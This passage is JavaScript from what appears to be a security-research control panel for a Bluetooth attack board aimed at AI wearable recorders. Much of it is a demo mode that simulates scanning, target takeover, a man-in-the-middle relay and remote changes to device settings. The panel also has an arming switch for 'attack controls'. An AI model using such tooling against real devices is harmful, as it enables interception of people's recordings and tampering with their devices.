// (a conference floor is exactly that). Completely inert unless ?demo=1 is set.
// The fake board parses the same command opcodes the firmware does and answers
// on the same status/info channels, so every control path runs unchanged.
function startDemo(){
  const now = () => Math.floor(Date.now()/1000);
  let clock = now();
  const SEED = [
    { dev:"Omi (current fw)", addr:"F9:F0:36:17:1A:5E (random)", name:"Omi-7A3F", rssi:-41, scope:"in-scope (open GATT)",
      lv:{gain:6,dim:50,mute:0,m15:1,charging:0,batt:92,codec:21,name:"Omi-7A3F"} },
    { dev:"Omi DevKit (early fw)", addr:"E8:1B:2C:77:90:AA (random)", name:"", rssi:-57, scope:"in-scope (open GATT)",
      lv:{gain:6,dim:100,mute:0,m15:0,charging:1,batt:77,codec:21,name:""} },
    { dev:"Fieldy", addr:"C1:43:A4:AE:44:8B (random)", name:"Fieldy", rssi:-66, scope:"in-scope (open GATT, unauthenticated SMP)" },
    { dev:"Plaud NotePin", addr:"A4:C1:38:9E:22:01 (random)", name:"Plaud", rssi:-73, scope:"bonded (encrypted)" },
    { dev:"Unknown wearable", addr:"6F:0E:55:12:84:D3 (random)", name:"", rssi:-81, scope:"not on BLE audio" },
  ];
  const macToSeed = {};
  SEED.forEach(s=>{ s._n=0; s._first=0; macToSeed[macOf(s.addr)]=s; });
  let held = null;   // { seed, mode, buzz, victim, fwd, lv }
  const macFromCmd = p => [p[7],p[6],p[5],p[4],p[3],p[2]].map(b=>b.toString(16).padStart(2,"0").toUpperCase()).join(":");
  function emitStatus(){
    ingestStatus(held
      ? { mode:held.mode, target:held.seed.addr, clock, buzz:held.buzz?1:0, victim:(held.mode==="mitm"&&held.victim)?1:0, fwd:held.fwd }
      : { mode:"scan", target:"-", clock, buzz:0 });
  }
  function handle(p){
    const op = p[0];
    if(op===0x06){ clock = (p[1]|(p[2]<<8)|(p[3]<<16)|(p[4]<<24))>>>0; emitStatus(); return; }
    if(op===0x04){ held=null; emitStatus(); return; }
    if(op===0x02){ return; }
    if(op===0x08){ if(held&&held.lv) ingestInfo(held.lv); return; }
    const seed = macToSeed[macFromCmd(p)]; if(!seed) return;
    if(op===0x03){ held={seed,mode:"held",buzz:false,victim:false,fwd:0, lv: seed.lv?{...seed.lv}:null}; emitStatus(); return; }
    if(op===0x05){ held={seed,mode:"mitm",buzz:false,victim:false,fwd:0, lv:null}; emitStatus();
      setTimeout(()=>{ if(held&&held.mode==="mitm"&&held.seed===seed){ held.victim=true; emitStatus(); } }, 2600); return; }
    if(op===0x01){ if(held) { held.buzz = p[8]===1; emitStatus(); } return; }
    if(op===0x07 && held && held.lv){ const sel=p[8];
      if(sel===0x11) held.lv.dim=p[9];
      else if(sel===0x12) held.lv.gain=p[9];
      else if(sel===0x15) held.lv.mute=p[9];
      else if(sel===0x14) held.lv.name=new TextDecoder().decode(p.slice(9));
      return; }
  }
  cmdChar = { writeValue: (buf)=>{ handle(new Uint8Array(buf.buffer ? buf.buffer : buf)); return Promise.resolve(); } };
  logCtrlChar = { writeValue: (buf)=>{ const c=new TextDecoder().decode(buf); ingestFwLog("[demo] firmware log replay mode -> "+c+"\r\n"); return Promise.resolve(); } };
  setLogButtons(true);
  setBoardClock = ()=>{};   // demo seeds its own clock
  $("sy-connState").textContent="connected (demo)"; $("sy-connState").className="pill good";
  $("sy-btnConnect").disabled=true; $("sy-btnDisconnect").disabled=false;
  log("DEMO MODE: synthetic board, no hardware. Remove ?demo=1 from the URL for a real board.");
  function tick(){
    // While holding a target the real board is off-air and streams no detections, so the
    // other cards hold steady (dimmed). Mirror that: only seed detections while scanning.
    if (!held) SEED.forEach(s=>{ s._n++; if(!s._first) s._first=now();
      const jitter = Math.round((Math.random()-0.5)*4);
      ingestDetection({ new:s._n===1, dev:s.dev, addr:s.addr, name:s.name,
        rssi: Math.max(-95,Math.min(-35,s.rssi+jitter)), scope:s.scope, n:s._n, first:s._first, last:now() });
    });
    if(held&&held.mode==="mitm"&&held.victim){ held.fwd += 8 + Math.floor(Math.random()*6); emitStatus(); }
    // synthetic firmware-log line so the device-console pane is demonstrable in rehearsal
    { const e=clock||now(), p=n=>String(n).padStart(2,"0");
      const msg = held ? ("holding "+held.seed.dev+(held.mode==="mitm"?(" relay fwd="+(held.fwd||0)):""))
                       : ("scan match: Omi F9:F0:36:17:1A:5E rssi "+(-40-Math.floor(Math.random()*12)));
      ingestFwLog("["+p(Math.floor(e/3600)%24)+":"+p(Math.floor(e/60)%60)+":"+p(e%60)+".000,000] <inf> bugged_out_sentry: "+msg+"\r\n"); }
  }
  tick(); const demoTimer = setInterval(tick, 2000);
  $("sy-btnDisconnect").onclick = ()=>{   // real teardown in demo (there is no BLE link to drop)
    clearInterval(demoTimer); held=null; cmdChar=null; devs.clear(); ingestStatus({mode:"scan",target:"-",clock,buzz:0});
    $("sy-connState").textContent="not connected"; $("sy-connState").className="pill bad";
    $("sy-btnConnect").disabled=false; $("sy-btnDisconnect").disabled=true;
    log("demo stopped. Reload with ?demo=1 to restart.");
  };
}

if ($("sy-btnConnect")) {
  $("sy-btnConnect").onclick = connect;
  $("sy-btnDisconnect").onclick = ()=>{
    if (cmdChar && (targetMac || pendingAddr)) {   // never drop the link with a target held or a takeover in flight: release it first
      log("releasing target before disconnect…");
      release();
      setTimeout(()=>{ if(server&&server.connected) server.disconnect(); }, 500);
    } else if (server && server.connected) { server.disconnect(); }
  };
  if ($("sy-btnClearLog")) $("sy-btnClearLog").onclick = ()=>{ const c=$("sy-console"); if(c) c.textContent=""; };
  if ($("sy-btnClearFwLog")) $("sy-btnClearFwLog").onclick = ()=>{ const c=$("sy-fwlog"); if(c) c.textContent=""; fwLogBuf=""; fwLogFull=""; };
  if ($("sy-btnDownloadFwLog")) $("sy-btnDownloadFwLog").onclick = downloadFwLog;
  if ($("sy-logAll"))  $("sy-logAll").onclick  = ()=>writeLogCtrl("A","replaying ALL stored history (this can take a while)");
  if ($("sy-logBoot")) $("sy-logBoot").onclick = ()=>writeLogCtrl("B","replaying from this boot");
  if ($("sy-logLive")) $("sy-logLive").onclick = ()=>writeLogCtrl("L","live only");
  if ($("sy-btnDeleteLog")) $("sy-btnDeleteLog").onclick = ()=>{
    if (confirm("Erase the sentry's stored log on the board? This wipes the flash log and cannot be undone.")) writeLogCtrl("X","erasing stored log (10-30s)...");
  };
  setLogButtons(false);   // enabled once the log service is attached on connect
  if ($("sy-arm")) $("sy-arm").onchange = (e)=>{ armed = e.target.checked; const w=e.target.closest(".arm"); if(w) w.classList.toggle("on", armed); log(armed?"attack controls ARMED":"attack controls locked"); render(); };
  setInterval(render, 5000);   // prune devices that have gone quiet, keep count/nearest honest
  if (new URLSearchParams(location.search).get("demo") === "1") startDemo();
  else if(!navigator.bluetooth){ $("sy-btnConnect").disabled=true; log("Web Bluetooth not available in this browser. Use desktop Chrome/Edge or Chrome on Android."); }
}
